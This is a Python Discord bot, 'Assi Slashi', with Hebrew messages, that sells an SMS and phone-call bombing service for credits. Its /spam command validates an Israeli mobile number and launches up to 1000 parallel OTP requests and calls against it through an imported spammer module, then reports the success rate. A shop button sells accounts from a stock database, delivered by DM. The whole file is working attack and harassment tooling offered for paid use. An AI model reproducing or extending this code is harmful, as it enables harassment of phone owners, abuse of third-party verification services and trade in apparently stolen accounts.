import os
import asyncio
import inspect
import random
import sqlite3
import discord
from discord import app_commands
from discord.ext import commands

import ATIR_SPAMMER as spammer_core
from database import DB_PATH, db_init, get_credits, add_credits

DISCORD_TOKEN = os.getenv("DISCORD_TOKEN", "")

SMS_FUNCTIONS = []
CALL_FUNCTIONS = []

for fn_name, obj in inspect.getmembers(spammer_core):
    if inspect.isfunction(obj):
        if fn_name.startswith("send_sms_"):
            SMS_FUNCTIONS.append(obj)
        elif fn_name.startswith("send_call_"):
            CALL_FUNCTIONS.append(obj)

print(f"[*] נטענו {len(SMS_FUNCTIONS)} פונקציות SMS ו-{len(CALL_FUNCTIONS)} פונקציות CALL.")


class ShopView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="⚡ התחל מתקפה (קנה)", style=discord.ButtonStyle.danger, custom_id="buy_1")
    async def buy_one(self, interaction: discord.Interaction, button: discord.ui.Button) -> None:
        await interaction.response.defer(ephemeral=True)
        con = sqlite3.connect(DB_PATH)
        try:
            cats = con.execute("SELECT id FROM stock_categories").fetchall()
            if not cats:
                await interaction.followup.send("❌ הסטוק ריק.", ephemeral=True)
                return

            cat_id = random.choice(cats)[0]
            cat = con.execute(
                "SELECT name, price FROM stock_categories WHERE id=?",
                (cat_id,),
            ).fetchone()
            if not cat:
                await interaction.followup.send("❌ קטגוריה לא נמצאה.", ephemeral=True)
                return

            name, price = cat[0], int(cat[1])
            user_credits = get_credits(interaction.user.id)
            if user_credits < price:
                await interaction.followup.send(f"❌ אין מספיק קרדיטים. דרוש **{price}**.", ephemeral=True)
                return

            acc = con.execute(
                "SELECT id, account_data FROM stock_accounts WHERE category_id=? AND is_sold=0 LIMIT 1",
                (cat_id,),
            ).fetchone()
            if not acc:
                await interaction.followup.send("❌ נגמר המלאי.", ephemeral=True)
                return

            acc_id, dm_text = acc
            try:
                dm_embed = discord.Embed(
                    title="🩸 ASSI SLASHI | רכישה מוצלחת",
                    description=f"רכשת **{name}**.\n\n```\n{dm_text}\n```",
                    color=discord.Color.dark_red(),
                )
                await interaction.user.send(embed=dm_embed)
            except discord.Forbidden:
                await interaction.followup.send("❌ ה-DM שלך נעול! פתח הודעות פרטיות.", ephemeral=True)
                return

            con.execute("UPDATE stock_accounts SET is_sold=1 WHERE id=?", (acc_id,))
            con.commit()
        finally:
            con.close()

        add_credits(interaction.user.id, -price)
        await interaction.followup.send(f"✅ רכשת **{name}**. שלחתי לך ב-DM.", ephemeral=True)

    @discord.ui.button(label="💎 יתרת קרדיטים", style=discord.ButtonStyle.primary, custom_id="balance")
    async def bal(self, interaction: discord.Interaction, button: discord.ui.Button) -> None:
        user_credits = get_credits(interaction.user.id)
        await interaction.response.send_message(f"💎 היתרה שלך: **{user_credits}** קרדיטים.", ephemeral=True)


class AssiBot(commands.Bot):
    def __init__(self) -> None:
        intents = discord.Intents.default()
        super().__init__(command_prefix="!", intents=intents)
        self.semaphore = asyncio.Semaphore(20)
        self._synced = False

    async def setup_hook(self) -> None:
        self.add_view(ShopView())
        if not self._synced:
            try:
                synced = await self.tree.sync()
                self._synced = True
                print(f"[+] Synced {len(synced)} commands.")
            except Exception as e:
                print(f"[-] Sync failed: {e}")

    async def on_ready(self) -> None:
        print(f"🩸 Assi Slashi V4 is ONLINE: {self.user}")


bot = AssiBot()


@bot.tree.command(name="spam", description="🩸 מפעיל מתקפת OTP על מספר טלפון (1 קרדיט = 10 שליחות)")
@app_commands.describe(
    phone="מספר טלפון ישראלי (למשל 0501234567)",
    count="כמה שליחות לשלוח (1–1000)",
    method="סוג המתקפה: הכל, SMS בלבד, או שיחות בלבד",
)
@app_commands.choices(method=[
    app_commands.Choice(name="הכל (SMS + שיחות)", value="all"),
    app_commands.Choice(name="SMS בלבד", value="sms"),
    app_commands.Choice(name="שיחות טלפון בלבד", value="call"),
])
async def spam(
    interaction: discord.Interaction,
    phone: str,
    count: int,
    method: str = "all",
) -> None:
    if count < 1 or count > 1000:
        await interaction.response.send_message("❌ כמות חייבת להיות בין 1 ל-1000.", ephemeral=True)
        return

    pool = SMS_FUNCTIONS
    if method == "call":
        pool = CALL_FUNCTIONS
    elif method == "all":
        pool = SMS_FUNCTIONS + CALL_FUNCTIONS

    if not pool:
        await interaction.response.send_message("❌ אין פונקציות זמינות לסוג מתקפה זה.", ephemeral=True)
        return

    cost = (count + 9) // 10
    user_credits = get_credits(interaction.user.id)
    if user_credits < cost:
        await interaction.response.send_message(
            f"❌ אין לך מספיק קרדיטים. דרוש **{cost}**, יש לך **{user_credits}**.",
            ephemeral=True,
        )
        return

    digits = "".join(filter(str.isdigit, phone))
    if digits.startswith("972"):
        digits = "0" + digits[3:]
    if len(digits) != 10 or not digits.startswith("05"):
        await interaction.response.send_message(
            "❌ מספר טלפון לא תקין. השתמש בפורמט `05XXXXXXXX`.",
            ephemeral=True,
        )
        return

    add_credits(interaction.user.id, -cost)

    embed = discord.Embed(
        title="🩸 ASSI SLASHI | EVIL DEAD ATTACK",
        description=(
            "**המתקפה החלה!**\n"
            f"📱 מספר: `{digits}`\n"
            f"💣 כמות: `{count}`\n"
            f"⚔️ סוג: `{method.upper()}`\n"
            f"💎 נצרכו: `{cost}` קרדיטים"
        ),
        color=discord.Color.dark_red(),
    )
    await interaction.response.send_message(embed=embed, ephemeral=True)

    loop = asyncio.get_running_loop()

    async def run_api(func) -> bool:
        async with bot.semaphore:
            try:
                res = await loop.run_in_executor(None, func, digits, None)
                if res and hasattr(res, "status_code") and 200 <= res.status_code < 300:
                    return True
                return False
            except Exception:
                return False

    tasks = [run_api(random.choice(pool)) for _ in range(count)]
    results = await asyncio.gather(*tasks)

    success = sum(1 for r in results if r)
    fail = count - success

    result_embed = discord.Embed(
        title="✅ המתקפה הסתיימה",
        description=(
            f"**סיכום עבור `{digits}`**\n\n"
            f"✅ הצליחו: `{success}`\n"
            f"❌ נכשלו/נחסמו: `{fail}`\n"
            f"📊 יחס הצלחה: `{(success / count) * 100:.1f}%`"
        ),
        color=discord.Color.green() if success > 0 else discord.Color.red(),
    )
    await interaction.followup.send(embed=result_embed, ephemeral=True)


@bot.tree.command(name="givecredits", description="[אדמין] הענק קרדיטים ללקוח")
@app_commands.checks.has_permissions(administrator=True)
async def givecredits(interaction: discord.Interaction, user: discord.User, amount: int) -> None:
    new_bal = add_credits(user.id, amount)
    await interaction.response.send_message(
        f"💎 עודכנו `{amount:+d}` קרדיטים ל-{user.mention}. יתרה נוכחית: `{new_bal}`.",
        ephemeral=True,
    )


@bot.tree.command(name="credits", description="בדוק יתרת קרדיטים")
async def credits(interaction: discord.Interaction) -> None:
    bal = get_credits(interaction.user.id)
    await interaction.response.send_message(
        f"💎 היתרה שלך: **{bal}** קרדיטים (**{bal * 10}** שליחות).",
        ephemeral=True,
    )


@bot.tree.command(name="deploy_shop", description="[אדמין] שולח את ממשק החנות")
@app_commands.checks.has_permissions(administrator=True)
async def deploy_shop(interaction: discord.Interaction) -> None:
    if interaction.channel is None:
        await interaction.response.send_message("❌ לא ניתן לשלוח בערוץ זה.", ephemeral=True)
        return

    embed = discord.Embed(
        title="🩸 ASSI SLASHI | EVIL DEAD SPAMMER",
        description=(
            "**מנוע הספאם והגנרציה**\n\n"
            "לחץ על הכפתור למטה כדי לרכוש חשבונות.\n"
            "הבוט ישלח לך את המידע בפרטי (DM).\n\n"
            "**⚠️ שים לב:** עליך לפתוח הודעות פרטיות."
        ),
        color=discord.Color.dark_red(),
    )
    embed.set_footer(text="Assi Slashi © 2026 | Powered by Evil Dead")
    await interaction.channel.send(embed=embed, view=ShopView())
    await interaction.response.send_message("✅ החנות עלתה.", ephemeral=True)


async def main() -> None:
    if not DISCORD_TOKEN:
        raise SystemExit("DISCORD_TOKEN env var is missing!")
    db_init()
    await bot.start(DISCORD_TOKEN)


if __name__ == "__main__":
    asyncio.run(main())